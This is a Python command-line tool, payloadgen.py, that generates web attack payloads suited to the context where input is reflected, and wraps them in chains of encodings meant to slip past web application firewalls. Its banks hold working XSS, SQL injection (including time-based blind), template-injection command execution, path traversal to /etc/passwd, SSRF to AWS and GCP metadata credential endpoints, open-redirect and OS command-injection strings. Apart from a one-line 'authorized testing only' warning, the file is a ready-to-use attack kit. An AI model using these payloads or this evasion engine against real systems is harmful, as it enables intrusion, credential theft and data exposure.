#!/usr/bin/env python3
# =============================================================================
#  payloadgen.py — context-aware payload engine with WAF-bypass encoder chains
# -----------------------------------------------------------------------------
#  WHY
#    Flat payload lists are dumb: an XSS payload that works in an HTML body is
#    useless inside a JS string or a URL parameter, and most get eaten by a WAF
#    on the first try. This engine does two smart things:
#
#      1. CONTEXT DETECTION — given a sample response (or an explicit --context),
#         it works out WHERE your input is reflected (HTML body / HTML attribute
#         / <script> / URL / JSON) and emits payloads that break OUT of exactly
#         that context. This is the difference between a reflected test that
#         fails and one that fires.
#
#      2. ENCODER CHAINS — wraps each payload in layered encodings
#         (URL, double-URL, HTML entities, unicode-escape, base64, case-mix)
#         to slip past naive signature WAFs. Chains are applied in order so you
#         can e.g. url(base64(payload)).
#
#  STDLIB ONLY. Python 3.8+. Safe to run with:  python3 -I payloadgen.py ...
#
#  USAGE
#    # detect context from a saved response and print tailored XSS payloads:
#    python3 payloadgen.py xss --reflect-file resp.html --marker CANARY123
#
#    # force a context and apply a url+base64 chain:
#    python3 payloadgen.py xss --context js --encode base64,url
#
#    # list built-in classes / encoders:
#    python3 payloadgen.py --list
#
#    # pipe into qsreplace to spray a URL list from the recon pipeline:
#    python3 payloadgen.py sqli --context url | while read p; do ... ; done
#
#  ⚠️ Payloads are for AUTHORIZED testing only (your labs / in-scope targets).
# =============================================================================
import argparse, base64, html, sys, urllib.parse

# -----------------------------------------------------------------------------
#  Payload banks, organised by vuln class and then by injection CONTEXT.
#  Keeping them here (not just flat files) lets the engine pick the right set.
# -----------------------------------------------------------------------------
PAYLOADS = {
    "xss": {
        # input reflected between tags: <div>HERE</div>
        "html": [
            "<script>alert(1)</script>",
            "<img src=x onerror=alert(1)>",
            "<svg onload=alert(1)>",
            "<details open ontoggle=alert(1)>",
            "<x onbeforeinput=alert(1) contenteditable>",
        ],
        # input reflected inside an attribute: <input value="HERE">
        "attribute": [
            '"><script>alert(1)</script>',
            '" autofocus onfocus=alert(1) x="',
            "' autofocus onfocus=alert(1) x='",
            '"><img src=x onerror=alert(1)>',
            '" onmouseover=alert(1) "',
        ],
        # input reflected inside <script>: var q = "HERE";
        "js": [
            "';alert(1)//",
            "\";alert(1)//",
            "</script><script>alert(1)</script>",
            "'-alert(1)-'",
            "\\'-alert(1)//",
        ],
        # input reflected in a URL/href: <a href="HERE">
        "url": [
            "javascript:alert(1)",
            "javascript:alert(document.domain)",
            "data:text/html,<script>alert(1)</script>",
        ],
        # WAF-bypass / polyglot set (context-agnostic last resort)
        "waf": [
            "jaVaScRipT:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//",
            "<svg/onload=alert(1)>",
            "<img src=x onerror=\"&#97;lert(1)\">",
            "<svG oNloAd=alert`1`>",
            "<math><mtext></mtext><script>alert(1)</script></math>",
        ],
    },
    "sqli": {
        # generic string-context breakouts
        "string": ["'", "''", "' OR '1'='1", "' OR '1'='1'-- -", "\" OR \"1\"=\"1"],
        # numeric context
        "numeric": ["1 OR 1=1", "1) OR (1=1", "1 OR 1=1-- -", "0 UNION SELECT NULL-- -"],
        # inside a URL param (what recon/gf feeds you)
        "url": ["'", "%27", "' OR 1=1-- -", "') OR ('1'='1", "1'||'1"],
        # time-based blind (DB-agnostic set)
        "blind": [
            "' OR SLEEP(5)-- -",
            "'; WAITFOR DELAY '0:0:5'-- -",
            "' OR pg_sleep(5)-- -",
            "'||(SELECT 1 FROM (SELECT SLEEP(5))x)||'",
        ],
    },
    "ssti": {
        "detect": ["${7*7}", "{{7*7}}", "<%= 7*7 %>", "#{7*7}", "{7*7}", "*{7*7}"],
        "exploit": [
            "{{7*'7'}}",                         # Jinja2 → 7777777
            "{{config.items()}}",
            "${T(java.lang.Runtime).getRuntime().exec('id')}",  # SpEL
            "<%= system('id') %>",               # ERB
        ],
    },
    "lfi": {
        "unix": ["../../../../etc/passwd", "....//....//etc/passwd",
                 "/etc/passwd%00", "php://filter/convert.base64-encode/resource=index"],
        "win": ["..\\..\\..\\windows\\win.ini", "../../../../windows/win.ini"],
    },
    "ssrf": {
        "basic": ["http://127.0.0.1/", "http://localhost/", "http://0.0.0.0/"],
        "cloud": ["http://169.254.169.254/latest/meta-data/",          # AWS IMDS
                  "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
                  "http://metadata.google.internal/computeMetadata/v1/"],  # GCP
        "bypass": ["http://127.1/", "http://2130706433/", "http://[::1]/",
                   "http://0x7f000001/", "http://localhost.attacker.com/"],
    },
    "redirect": {
        "url": ["//evil.com", "/\\evil.com", "https:evil.com", "https://evil.com",
                "http://target.com@evil.com", "/%2f%2fevil.com"],
    },
    "cmdi": {
        "unix": ["; id", "| id", "|| id", "`id`", "$(id)", "%0aid", "; sleep 5"],
        "win": ["& whoami", "| whoami", "&& whoami", "%0awhoami"],
    },
}

# -----------------------------------------------------------------------------
#  Encoder chain functions. Each takes/returns a string so they compose.
# -----------------------------------------------------------------------------
def enc_url(s):        return urllib.parse.quote(s, safe="")
def enc_urldouble(s):  return urllib.parse.quote(enc_url(s), safe="")
def enc_html(s):       return html.escape(s).replace("/", "&#47;")
def enc_unicode(s):    return "".join("\\u%04x" % ord(c) for c in s)
def enc_base64(s):     return base64.b64encode(s.encode()).decode()
def enc_mixcase(s):    # alternate case to dodge case-sensitive signatures
    return "".join(c.upper() if i % 2 else c.lower() for i, c in enumerate(s))

ENCODERS = {
    "url": enc_url, "urldouble": enc_urldouble, "html": enc_html,
    "unicode": enc_unicode, "base64": enc_base64, "mixcase": enc_mixcase,
}

# Reflection fingerprints: which context is the marker sitting in?
def detect_context(resp: str, marker: str) -> str:
    """Best-effort guess of the reflection context around `marker`."""
    i = resp.find(marker)
    if i == -1:
        return "unknown"
    before = resp[max(0, i - 120):i]
    after = resp[i + len(marker): i + len(marker) + 40]
    low = before.lower()
    # inside a <script> block (no closing </script> seen before the marker)
    if low.rfind("<script") > low.rfind("</script>"):
        return "js"
    # inside an attribute value: an unclosed quote right before the marker
    tail = before.rstrip()
    if tail.endswith('="') or tail.endswith("='") or tail.endswith('="' ) \
       or (tail[-1:] in ('"', "'") and "=" in tail[-30:]):
        return "attribute"
    # inside an href/src URL attribute
    if "href=" in low[-40:] or "src=" in low[-40:]:
        return "url"
    return "html"

def contexts_for(vclass: str):
    return list(PAYLOADS.get(vclass, {}).keys())

def build(vclass, context, encoders):
    """Return the (optionally encoded) payload list for a class+context."""
    bank = PAYLOADS.get(vclass, {})
    if context and context in bank:
        items = list(bank[context])
    else:
        # no context → merge every bucket (dedup, keep order)
        seen, items = set(), []
        for b in bank.values():
            for p in b:
                if p not in seen:
                    seen.add(p); items.append(p)
    for name in encoders:
        fn = ENCODERS[name]
        items = [fn(p) for p in items]
    return items

def main():
    ap = argparse.ArgumentParser(
        description="Context-aware payload engine with WAF-bypass encoder chains.")
    ap.add_argument("vclass", nargs="?", help="vuln class: " + ", ".join(PAYLOADS))
    ap.add_argument("--context", help="force a context (see --list)")
    ap.add_argument("--reflect-file", help="a saved response to auto-detect context from")
    ap.add_argument("--marker", default="CANARY", help="your canary token in that response")
    ap.add_argument("--encode", default="", help="comma-separated encoder chain, applied in order")
    ap.add_argument("--list", action="store_true", help="list classes, contexts, encoders")
    args = ap.parse_args()

    if args.list or not args.vclass:
        print("Classes & contexts:")
        for k, v in PAYLOADS.items():
            print(f"  {k:10s} → {', '.join(v.keys())}")
        print("\nEncoders (chain with --encode a,b,c):")
        print("  " + ", ".join(ENCODERS))
        print("\nExample:")
        print("  python3 payloadgen.py xss --reflect-file resp.html --marker CANARY123")
        print("  python3 payloadgen.py sqli --context url --encode url")
        return

    if args.vclass not in PAYLOADS:
        sys.exit(f"unknown class '{args.vclass}'. Try --list.")

    context = args.context
    if args.reflect_file and not context:
        try:
            resp = open(args.reflect_file, encoding="utf-8", errors="ignore").read()
            context = detect_context(resp, args.marker)
            print(f"# detected context: {context}  (marker '{args.marker}')", file=sys.stderr)
        except OSError as e:
            sys.exit(f"could not read {args.reflect_file}: {e}")

    encoders = [e.strip() for e in args.encode.split(",") if e.strip()]
    for e in encoders:
        if e not in ENCODERS:
            sys.exit(f"unknown encoder '{e}'. Options: {', '.join(ENCODERS)}")

    for payload in build(args.vclass, context, encoders):
        print(payload)

if __name__ == "__main__":
    main()
